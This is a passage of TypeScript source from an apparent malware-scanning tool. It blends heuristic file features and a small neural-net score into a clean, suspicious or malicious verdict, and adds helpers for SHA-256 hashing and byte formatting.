    overallEntropy / 8.0,
    corroboratedSignals >= 1 ? spikeScore : spikeScore * 0.2,
    formatRisk,
    corroboratedSignals >= 1 ? behavioralScore : behavioralScore * 0.25,
    corroboratedSignals >= 1 ? obfuscationScore : obfuscationScore * 0.25,
    stealthScore,
    corroboratedSignals >= 1 ? persistenceScore : persistenceScore * 0.25,
    hasEicar ? 1.0 : 0.0,
  ];

  const ml = runTinyMlp(features);

  let detScore = 0;
  if (hasEicar) detScore += 98.0;
  if (extensionMismatch) detScore += 55.0;
  if (doubleExtension) detScore += 48.0;
  if (hiddenExecutable) detScore += 25.0;
  if (hasWxSection && (spikeScore >= 0.45 || acc.indicatorCount >= 1)) {
    detScore += acc.highConfCount >= 1 ? 58.0 : 32.0;
  }
  if (hasPackerSection && (hasWxSection || acc.indicatorCount >= 1)) {
    detScore += 20.0;
  }
  detScore += behavioralScore * 45.0;
  detScore += obfuscationScore * 40.0;
  detScore += persistenceScore * 50.0;
  detScore += corroboratedSignals >= 1 ? spikeScore * 35.0 : spikeScore * 10.0;
  detScore = Math.min(100, detScore);

  let combined = 0.55 * detScore + 0.45 * ml.mlRiskScore;
  if (hasEicar && combined < 98.0) combined = 98.5;
  if (corroboratedSignals === 0 && combined > 26.0) combined = 26.0;
  combined = Math.min(100, combined);

  let independentSignals = corroboratedSignals;
  if (spikeScore >= 0.55 && corroboratedSignals >= 1) {
    independentSignals++;
  }

  let verdict: ThreatVerdict = 'CLEAN';
  if (hasEicar) {
    verdict = 'MALICIOUS';
  } else if (corroboratedSignals === 0) {
    verdict = 'CLEAN';
  } else if (combined >= MALICIOUS_THRESHOLD && independentSignals >= 2) {
    verdict = 'MALICIOUS';
  } else if (combined >= SUSPICIOUS_THRESHOLD) {
    verdict = 'SUSPICIOUS';
  }

  if (verdict !== 'CLEAN' && reasons.length === 0) {
    reasons.push('Multi-feature heuristic & neural risk threshold exceeded');
  }

  return {
    filename: safeName,
    byteLength: bytes.length,
    detectedArch,
    hasWxSection,
    archiveEntriesScanned,
    overallEntropy,
    maxChunkEntropy,
    spikeScore,
    formatRisk,
    stealthScore,
    behavioralScore,
    obfuscationScore,
    persistenceScore,
    signatureMatched: hasEicar,
    deterministicScore: detScore,
    mlRiskScore: ml.mlRiskScore,
    aggregatedScore: combined,
    verdict,
    topFeatureName: ml.topFeatureName,
    reasons,
    classProbabilities: {
      clean: ml.probabilities[0],
      suspicious: ml.probabilities[1],
      malicious: ml.probabilities[2],
    },
  };
}

export async function sha256Hex(bytes: Uint8Array): Promise<string> {
  const copy = new Uint8Array(bytes.byteLength);
  copy.set(bytes);
  const digest = await globalThis.crypto.subtle.digest('SHA-256', copy.buffer);
  const view = new Uint8Array(digest);
  return Array.from(view)
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
}

export function formatBytes(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}
